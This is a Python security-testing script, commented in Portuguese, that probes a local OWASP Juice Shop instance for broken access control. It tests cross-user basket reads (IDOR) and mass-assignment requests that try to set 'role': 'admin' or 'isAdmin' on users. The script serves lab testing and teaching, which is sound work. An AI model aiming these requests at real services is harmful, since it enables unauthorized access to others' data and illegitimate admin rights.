#!/usr/bin/env python3
"""
Verificação Defensiva de Controle de Segurança — PTES (Privilege Escalation Testing)
Alvo: OWASP Juice Shop (http://localhost:3000)
Objetivo:
  1. Autenticado como usuário A, tentar acessar o carrinho de compras pertencente ao
     usuário B via /rest/basket/:id (acesso horizontal cruzado).
  2. No estilo PTES de testar escalonamento de privilégio além do acesso cruzado simples,
     enviar campos adicionais sugerindo privilégio elevado ("role": "admin",
     "isAdmin": True, "UserId": <id_B>) em parâmetros/corpo de requisição para verificar
     se a API aceita ou é influenciada por esses atributos extras (Mass Assignment /
     Parameter Tampering).
"""

import uuid
import requests

BASE_URL = "http://localhost:3000"
TIMEOUT = 10


def create_and_login_user(tag: str) -> dict:
    uid = uuid.uuid4().hex[:8]
    email = f"ptes_privesc_{tag}_{uid}@test.local"
    password = f"Pass!{uid}"
    reg_payload = {
        "email": email,
        "password": password,
        "passwordRepeat": password,
        "securityQuestion": {"id": 1, "question": "Your eldest siblings middle name?"},
        "securityAnswer": "test",
    }
    r_reg = requests.post(f"{BASE_URL}/api/Users", json=reg_payload, timeout=TIMEOUT)
    r_reg.raise_for_status()
    user_id = r_reg.json()["data"]["id"]

    r_login = requests.post(
        f"{BASE_URL}/rest/user/login",
        json={"email": email, "password": password},
        timeout=TIMEOUT,
    )
    r_login.raise_for_status()
    auth = r_login.json()["authentication"]
    return {
        "tag": tag,
        "email": email,
        "user_id": user_id,
        "basket_id": auth["bid"],
        "token": auth["token"],
    }


def run_ptes_view_basket_and_privesc():
    print("=" * 78)
    print("TESTE DE VERIFICAÇÃO DEFENSIVA — PTES (Privilege Escalation & Acesso Cruzado a Carrinho)")
    print("=" * 78)

    user_a = create_and_login_user("UserA")
    user_b = create_and_login_user("UserB")
    headers_a = {"Authorization": f"Bearer {user_a['token']}"}

    print(f"[Setup] Usuário A: id={user_a['user_id']}, basket_id={user_a['basket_id']}")
    print(f"[Setup] Usuário B: id={user_b['user_id']}, basket_id={user_b['basket_id']}")

    # Parte 1: Acesso cruzado ao carrinho de B (/rest/basket/:id)
    print("\n--- Parte 1: Acesso Horizontal Cruzado (GET /rest/basket/:id) ---")
    r_cross = requests.get(f"{BASE_URL}/rest/basket/{user_b['basket_id']}", headers=headers_a, timeout=TIMEOUT)
    cross_vulnerable = r_cross.status_code == 200
    print(f"  GET /rest/basket/{user_b['basket_id']} (token de A) -> HTTP {r_cross.status_code}")
    if cross_vulnerable:
        b_data = r_cross.json().get("data", {})
        print(f"  -> FALHA DE AUTORIZAÇÃO: Carrinho de B retornado (id={b_data.get('id')}, UserId={b_data.get('UserId')})")
    else:
        print("  -> OK: Acesso negado.")

    # Parte 2: Tentativas de escalonamento de privilégio com campos extras (role, isAdmin, UserId)
    print("\n--- Parte 2: Testes de Escalonamento de Privilégio via Campos Extras (PTES) ---")
    privesc_findings = []

    # 2.1 Parâmetros de query e corpo JSON em GET /rest/basket/:id
    extra_params = {"role": "admin", "isAdmin": "true", "UserId": str(user_b["user_id"])}
    extra_body = {"role": "admin", "isAdmin": True, "UserId": user_b["user_id"]}
    r_basket_extra = requests.get(
        f"{BASE_URL}/rest/basket/{user_b['basket_id']}",
        headers=headers_a,
        params=extra_params,
        json=extra_body,
        timeout=TIMEOUT,
    )
    print(
        f"  [2.1] GET /rest/basket/{user_b['basket_id']} com params/body {extra_body} -> HTTP {r_basket_extra.status_code} "
        "(Endpoint já não valida propriedade do carrinho; campos extras ignorados sem erro)"
    )

    # 2.2 Tentativa de elevar o próprio Usuário A via PUT /api/Users/:id_A enviando role="admin" e isAdmin=True
    put_self_payload = {"role": "admin", "isAdmin": True}
    r_put_self = requests.put(
        f"{BASE_URL}/api/Users/{user_a['user_id']}",
        headers=headers_a,
        json=put_self_payload,
        timeout=TIMEOUT,
    )
    self_role = None
    if r_put_self.status_code == 200:
        self_role = r_put_self.json().get("data", {}).get("role")
    print(
        f"  [2.2] PUT /api/Users/{user_a['user_id']} com {put_self_payload} -> HTTP {r_put_self.status_code} | role resultante={self_role!r}"
    )
    if r_put_self.status_code == 200 and self_role == "admin":
        privesc_findings.append(f"PUT /api/Users/{user_a['user_id']} aceitou alteração de role para 'admin'")

    # 2.3 Tentativa de alterar outro usuário (B) via PUT /api/Users/:id_B autenticado como A
    put_other_payload = {"role": "admin", "UserId": user_b["user_id"]}
    r_put_other = requests.put(
        f"{BASE_URL}/api/Users/{user_b['user_id']}",
        headers=headers_a,
        json=put_other_payload,
        timeout=TIMEOUT,
    )
    print(f"  [2.3] PUT /api/Users/{user_b['user_id']} (autenticado como A) com {put_other_payload} -> HTTP {r_put_other.status_code}")
    if r_put_other.status_code == 200:
        privesc_findings.append(
            f"PUT /api/Users/{user_b['user_id']} permitiu que o Usuário A modificasse o registro do Usuário B (HTTP 200)"
        )

    # 2.4 Tentativa de Mass Assignment na criação de conta (POST /api/Users com role="admin" e isAdmin=True)
    uid_adm = uuid.uuid4().hex[:8]
    mass_payload = {
        "email": f"ptes_mass_admin_{uid_adm}@test.local",
        "password": f"Pass!{uid_adm}",
        "passwordRepeat": f"Pass!{uid_adm}",
        "role": "admin",
        "isAdmin": True,
    }
    r_mass = requests.post(f"{BASE_URL}/api/Users", json=mass_payload, timeout=TIMEOUT)
    created_role = None
    if r_mass.status_code in (200, 201):
        created_role = r_mass.json().get("data", {}).get("role")
    print(
        f"  [2.4] POST /api/Users com Mass Assignment ('role': 'admin', 'isAdmin': True) -> HTTP {r_mass.status_code} | role atribuído={created_role!r}"
    )
    if created_role == "admin":
        privesc_findings.append(
            "Mass Assignment em POST /api/Users aceitou 'role': 'admin' na criação de usuário, concedendo privilégio administrativo!"
        )

    print("\n" + "=" * 78)
    print("RESUMO DA AVALIAÇÃO PTES (Acesso Cruzado e Escalonamento de Privilégio)")
    print("=" * 78)
    print(f"1. Acesso cruzado ao carrinho (/rest/basket/:id) : {'VULNERÁVEL (HTTP 200 - IDOR confirmado)' if cross_vulnerable else 'CONTROLADO'}")
    print(f"2. Escalonamento de privilégio via campos extras : {len(privesc_findings)} vulnerabilidade(s) confirmada(s)")
    for finding in privesc_findings:
        print(f"   - ACHADO CRÍTICO: {finding}")
    print("=" * 78)


if __name__ == "__main__":
    run_ptes_view_basket_and_privesc()
